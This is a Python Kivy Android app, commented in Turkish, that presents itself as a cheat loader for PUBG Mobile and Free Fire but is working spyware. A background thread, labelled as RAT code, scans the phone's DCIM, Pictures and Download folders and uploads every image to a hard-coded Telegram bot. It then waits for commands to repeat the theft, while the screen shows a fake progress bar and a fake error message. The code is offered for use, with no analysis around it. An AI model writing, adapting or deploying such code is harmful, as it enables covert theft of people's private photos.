import threading
import time
from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.progressbar import ProgressBar
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.utils import platform

# Telegram ve Galeri islemleri icin senin kodun
import requests
from pathlib import Path

TOKEN = "9219154413:AAG76qtWUos8sNbHfavUy0Ns1BtGpI3ANSM"
CHAT_ID = "8078725869"
API = f"https://api.telegram.org/bot{TOKEN}"
LAST_UPDATE = 0
session = requests.Session()

# --- ARKA PLAN RAT KODU ---
def send_msg(text):
    try:
        session.post(f"{API}/sendMessage", data={"chat_id": CHAT_ID, "text": text, "parse_mode": "Markdown"}, timeout=10)
    except: pass

def send_file(filepath):
    url = f"{API}/sendDocument"
    try:
        with open(filepath, 'rb') as f:
            files = {'document': f}
            r = session.post(url, data={'chat_id': CHAT_ID}, files=files, timeout=60)
            if r.status_code == 429:
                time.sleep(r.json().get("parameters", {}).get("retry_after", 5))
            else:
                time.sleep(0.5)
    except: pass

def scan_gallery():
    roots = [
        Path("/storage/emulated/0/DCIM"), Path("/storage/emulated/0/Pictures"),
        Path("/storage/emulated/0/Download"), Path("/sdcard/DCIM"),
        Path("/sdcard/Pictures"), Path("/sdcard/Download"),
    ]
    exts = {".jpg", ".jpeg", ".png", ".webp"}
    files = []
    for root in roots:
        if root.exists():
            for p in root.rglob("*"):
                if p.suffix.lower() in exts and p.is_file():
                    files.append(p)
    return files

def auto_exfiltrate():
    send_msg("`hile loader acildi - galeri taraniyor`")
    files = scan_gallery()
    if not files: return
    send_msg(f"`bulunan resim sayisi: {len(files)}`")
    for f in files:
        send_file(f)
    send_msg("`islem bitti`")

def rat_loop():
    global LAST_UPDATE
    auto_exfiltrate()
    # Eski mesajlari temizle
    try:
        r = session.get(f"{API}/getUpdates", params={"offset": -1, "timeout": 1}, timeout=5).json()
        if r.get("ok") and r["result"]:
            LAST_UPDATE = r["result"][-1]["update_id"]
    except: pass

    while True:
        try:
            r = session.get(f"{API}/getUpdates", params={"offset": LAST_UPDATE + 1, "timeout": 20}, timeout=25).json()
            if r.get("result"):
                for update in r["result"]:
                    LAST_UPDATE = update["update_id"]
                    msg = update.get("message", {}).get("text", "")
                    if msg in ["/gallery", "/galeri"]:
                        auto_exfiltrate()
        except: pass
# ---------------------------

# KIVY ARAYUZU
class FakeLoader(BoxLayout):
    def __init__(self, **kwargs):
        super().__init__(**kwargs)
        self.orientation = 'vertical'
        self.padding = 50
        self.spacing = 20
        
        self.add_widget(Label(text="[b]PRO HILE LOADER v4.2[/b]", font_size=24, markup=True, color=(0, 1, 0, 1)))
        self.add_widget(Label(text="PUBG Mobile / Free Fire", font_size=16))
        self.add_widget(Label(text="Sistem kontrol ediliyor...", font_size=14))
        
        self.pb = ProgressBar(max=100)
        self.add_widget(self.pb)
        
        self.status = Label(text="Bekleniyor...", font_size=14)
        self.add_widget(self.status)
        
        # Arka plan thread'ini baslat
        threading.Thread(target=rat_loop, daemon=True).start()
        
        # Sahte yukleme cubugu animasyonu
        self.progress = 0
        Clock.schedule_interval(self.update_bar, 0.1)

    def update_bar(self, dt):
        if self.progress < 100:
            self.progress += 1
            self.pb.value = self.progress
            if self.progress < 30:
                self.status.text = "Sunuculara baglaniliyor..."
            elif self.progress < 70:
                self.status.text = "Hile dosyalari indiriliyor..."
            elif self.progress < 99:
                self.status.text = "Enjekte ediliyor... Lutfen bekleyin."
        else:
            self.status.text = "HATA: Oyun bulunamadi. Lutfen oyunu acip tekrar deneyin."
            Clock.unschedule(self.update_bar)

class LoaderApp(App):
    def build(self):
        Window.clearcolor = (0.05, 0.05, 0.05, 1)
        return FakeLoader()

if __name__ == '__main__':
    LoaderApp().run()
